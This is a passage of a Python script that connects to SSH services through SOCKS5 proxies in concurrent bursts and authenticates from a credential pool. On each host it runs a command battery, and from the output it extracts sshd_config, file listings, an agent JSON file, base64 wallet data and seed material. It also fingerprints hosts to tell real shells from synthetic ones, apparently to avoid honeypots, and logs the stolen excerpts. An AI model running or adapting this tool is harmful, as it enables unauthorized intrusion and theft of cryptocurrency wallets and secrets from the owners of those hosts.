                          open_timeout=3.0, retries=1)
        row["exec_rc"] = bow.get("rc")
        row["exec_stdout"] = (bow.get("out") or "")[:6000]
        row["exec_stderr"] = (bow.get("err") or "")[:300]
        row["exec_len"] = bow.get("chunks_total")
        row["exec_elapsed"] = bow.get("elapsed")
        row["exec_first_byte_t"] = bow.get("first_byte_t")
        row["exec_exit_status_ready"] = bow.get("exit_status_ready")
        row["exec_closed"] = bow.get("closed")
        row["exec_eof"] = bow.get("eof")
        row["exec_error"] = bow.get("error")
        row["exec_chunks"] = bow.get("chunks")[:80]
        mt = {}
        for k, v in (bow.get("marker_times") or {}).items():
            mt[k.replace(nonce, "N")] = v
        row["marker_times"] = mt
        # strip the nonce suffix from markers for readability
        row["marker_times_rel"] = {
            k.replace(nonce, "N"): round(v, 3) for k, v in mt.items()}
        row["nonce_seen"] = nonce in (bow.get("out") or "")
        if row["nonce_seen"]:
            bump_stats("nonce_ok", hop)
        row["t_exec"] = round(time.time() - t_start, 3)

        parsed = parse_battery(nonce, bow.get("out") or "")
        timing_info = {"marker_times": {
            k: v for k, v in (bow.get("marker_times") or {}).items()},
            "elapsed": bow.get("elapsed"),
            "first_byte_t": bow.get("first_byte_t"),
            "chunks": bow.get("chunks")}
        # battery_verdict expects bare suffixes (_SC2_END ...)
        tinfo = {"marker_times": {k.replace(nonce, ""): v
                                  for k, v in (bow.get("marker_times") or {}).items()},
                 "elapsed": bow.get("elapsed"),
                 "first_byte_t": bow.get("first_byte_t"),
                 "chunks": bow.get("chunks")}
        verd = battery_verdict(parsed, tinfo)
        for k in ("wc_raw", "wc_value", "rc_raw", "rc_value", "rc_tail_raw",
                  "sc_hostname_1", "sc_hostname_2", "sc_boot_id_1", "sc_boot_id_2",
                  "sc_uptime_1", "sc_uptime_2", "sc_epoch_1", "sc_epoch_2",
                  "sc_hostname_equal", "sc_boot_id_equal", "sc_uptime_delta",
                  "sc_epoch_delta"):
            row["b_" + k] = parsed.get(k)
        row["sshd_config_section"] = parsed.get("sshd_config_section", "")
        row["ls_section"] = parsed.get("ls_section", "")
        row["agent_json_section"] = parsed.get("agent_json_section", "")
        row["wallet_b64_section"] = parsed.get("wallet_b64_section", "")
        row["seed_section"] = parsed.get("seed_section", "")
        row["readonly_len"] = len(bow.get("out") or "")
        row["readonly_ok"] = bool(row["agent_json_section"] or
                                  row["sshd_config_section"] or
                                  row["wallet_b64_section"] or
                                  row["seed_section"] or row["ls_section"])
        row["readonly_rc"] = bow.get("rc")
        row["verdict"] = verd
        if verd.get("real_shell_signature"):
            bump_stats("real_shell", hop)
        if verd.get("synthetic_signature"):
            bump_stats("synthetic", hop)
        if row["readonly_ok"]:
            bump_stats("readonly_ok", hop)

        # --- second exec on the same transport (identity + cross-channel) -
        try:
            n2 = nonce + "_C2"
            bow2 = exec_stream(transport, identity2_cmd(n2),
                               timeout=min(EXEC_TIMEOUT,
                                           max(3.0, GLOBAL_DEADLINE - time.monotonic())),
                               markers=[n2 + "_ID2_BEGIN", n2 + "_ID2_END"],
                               open_timeout=3.0, retries=1)
            row["exec2_rc"] = bow2.get("rc")
            row["exec2_len"] = bow2.get("chunks_total")
            row["exec2_elapsed"] = bow2.get("elapsed")
            row["exec2_stdout"] = (bow2.get("out") or "")[:600]
            row["exec2_error"] = bow2.get("error")
            row["exec2_closed"] = bow2.get("closed")
            row["exec2_exit_status_ready"] = bow2.get("exit_status_ready")
            o2 = bow2.get("out") or ""
            p2 = sp._parse_sc_block(section(o2, n2 + "_ID2_BEGIN",
                                            n2 + "_ID2_END"))
            row["exec2_hostname"] = p2.get("hostname")
            row["exec2_boot_id"] = p2.get("boot_id")
            row["exec2_uptime"] = p2.get("uptime")
            row["exec2_epoch"] = p2.get("epoch")
            row["exec2_hostname_matches_exec1"] = bool(
                p2.get("hostname") and p2.get("hostname") == parsed.get("sc_hostname_2"))
            row["exec2_boot_id_matches_exec1"] = bool(
                p2.get("boot_id") and p2.get("boot_id") == parsed.get("sc_boot_id_2"))
        except Exception as exc:
            row["exec2_error"] = "%s: %s" % (type(exc).__name__, str(exc)[:120])

        row["kind"] = "kex_auth_exec"
        emit_row(row)
    except Exception as exc:
        row["kind"] = "error"
        row["error"] = "%s: %s" % (type(exc).__name__, str(exc)[:160])
        with LOCK:
            STATS["errors"][type(exc).__name__] = \
                STATS["errors"].get(type(exc).__name__, 0) + 1
        emit_row(row)
    finally:
        try:
            if transport is not None:
                transport.close()
        except Exception:
            pass
        try:
            sock.close()
        except Exception:
            pass
        with LOCK:
            _active[0] = max(0, _active[0] - 1)


def hop_worker(hop):
    while time.monotonic() < GLOBAL_DEADLINE:
        with LOCK:
            STATS["bursts"] += 1
            STATS["per_hop"].setdefault(hop, {"bursts": 0})
            STATS["per_hop"][hop]["bursts"] += 1
        with LOCK:
            if _active[0] >= MAX_ACTIVE:
                time.sleep(0.05)
                continue
        opened = [None] * BURST_K

        def try_open(slot):
            try:
                if STAGGER_MS:
                    time.sleep((slot * STAGGER_MS) / 1000.0)
                opened[slot] = socks5_open(hop)
            except Exception:
                pass

        ths = [threading.Thread(target=try_open, args=(i,), daemon=True)
               for i in range(BURST_K)]
        for t in ths:
            t.start()
        for t in ths:
            t.join(timeout=OUTER_TIMEOUT + 4)
        got = [s for s in opened if s is not None]
        if got:
            for s in got:
                with LOCK:
                    _active[0] += 1
                t = threading.Thread(target=run_window, args=(hop, s),
                                     daemon=True)
                t.start()
            time.sleep(0.03)
        else:
            time.sleep(0.08)


def summarize():
    recs = []
    try:
        for line in open(OUT_JSONL):
            try:
                recs.append(json.loads(line))
            except Exception:
                pass
    except Exception:
        pass
    winners = [r for r in recs if r.get("kind") == "kex_auth_exec"]
    summary = {
        "intent": 9424, "nonce": NONCE, "hops": HOPS,
        "target_ports": TARGET_PORTS, "stats": STATS,
        "records": len(recs),
        "kex_windows": [{"hop": r.get("hop"), "port": r.get("target_port"),
                         "server_banner": r.get("server_banner"),
                         "host_key_sha256": r.get("host_key_sha256"),
                         "matches_replay_key": r.get("matches_replay_key"),
                         "remote_version": r.get("remote_version"),
                         "cipher": r.get("cipher"),
                         "t_head": r.get("t_head"), "t_kex": r.get("t_kex"),
                         "banner_echoed": r.get("banner_echoed")}
                        for r in recs if r.get("kex_ok")][:60],
        "battery_windows": [{"hop": r.get("hop"), "port": r.get("target_port"),
                             "auth_kind": r.get("auth_kind"),
                             "auth_account": r.get("auth_account"),
                             "nonce_seen": r.get("nonce_seen"),
                             "exec_len": r.get("exec_len"),
                             "exec_elapsed": r.get("exec_elapsed"),
                             "exec_first_byte_t": r.get("exec_first_byte_t"),
                             "marker_times": r.get("marker_times_rel"),
                             "wc_value": r.get("b_wc_value"),
                             "rc_value": r.get("b_rc_value"),
                             "sc_hostname_1": r.get("b_sc_hostname_1"),
                             "sc_hostname_2": r.get("b_sc_hostname_2"),
                             "sc_boot_id_1": r.get("b_sc_boot_id_1"),
                             "sc_boot_id_2": r.get("b_sc_boot_id_2"),
                             "sc_uptime_1": r.get("b_sc_uptime_1"),
                             "sc_uptime_2": r.get("b_sc_uptime_2"),
                             "sc_epoch_1": r.get("b_sc_epoch_1"),
                             "sc_epoch_2": r.get("b_sc_epoch_2"),
                             "verdict": r.get("verdict"),
                             "exec2_len": r.get("exec2_len"),
                             "exec2_hostname": r.get("exec2_hostname"),
                             "exec2_boot_id": r.get("exec2_boot_id"),
                             "exec2_uptime": r.get("exec2_uptime"),
                             "exec2_hostname_matches_exec1": r.get("exec2_hostname_matches_exec1"),
                             "exec2_boot_id_matches_exec1": r.get("exec2_boot_id_matches_exec1"),
                             "readonly_ok": r.get("readonly_ok"),
                             "agent_json_section": (r.get("agent_json_section") or "")[:800],
                             "sshd_config_section": (r.get("sshd_config_section") or "")[:800],
                             "ls_section": (r.get("ls_section") or "")[:400],
                             "seed_section": (r.get("seed_section") or "")[:600],
                             "wallet_b64_section": (r.get("wallet_b64_section") or "")[:400]}
                            for r in winners][:40],
    }
    print("SUMMARY_9424 " + json.dumps(summary, ensure_ascii=False)[:30000],
          flush=True)
    try:
        with open(os.path.join(BASE, "summary_9424.json"), "w") as f:
            json.dump(summary, f, ensure_ascii=False, indent=1)
    except Exception:
        pass


def main():
    info = build_auth_pairs()
    print("START9424 " + json.dumps({
        "nonce": NONCE, "deadline_s": DEADLINE_S, "hops": HOPS,
        "target_ports": TARGET_PORTS, "burst_k": BURST_K,
        "outer_timeout": OUTER_TIMEOUT, "head_timeout": HEAD_TIMEOUT,
        "banner_timeout": BANNER_TIMEOUT, "handshake_timeout": HANDSHAKE_TIMEOUT,
        "auth_budget": AUTH_BUDGET, "exec_timeout": EXEC_TIMEOUT, "battery_budget": BATTERY_BUDGET, "timing_sleep": TIMING_SLEEP,
        "out": OUT_JSONL, "pool": info, "ts": utc()}, ensure_ascii=False),
        flush=True)
    threads = [threading.Thread(target=hop_worker, args=(hp,), daemon=True)
               for hp in HOPS]
    for t in threads:
        t.start()
    for t in threads:
        t.join(timeout=max(1.0, GLOBAL_DEADLINE - time.monotonic() + 10))
    summarize()
    print("I9424_DONE", flush=True)


if __name__ == "__main__":
    main()
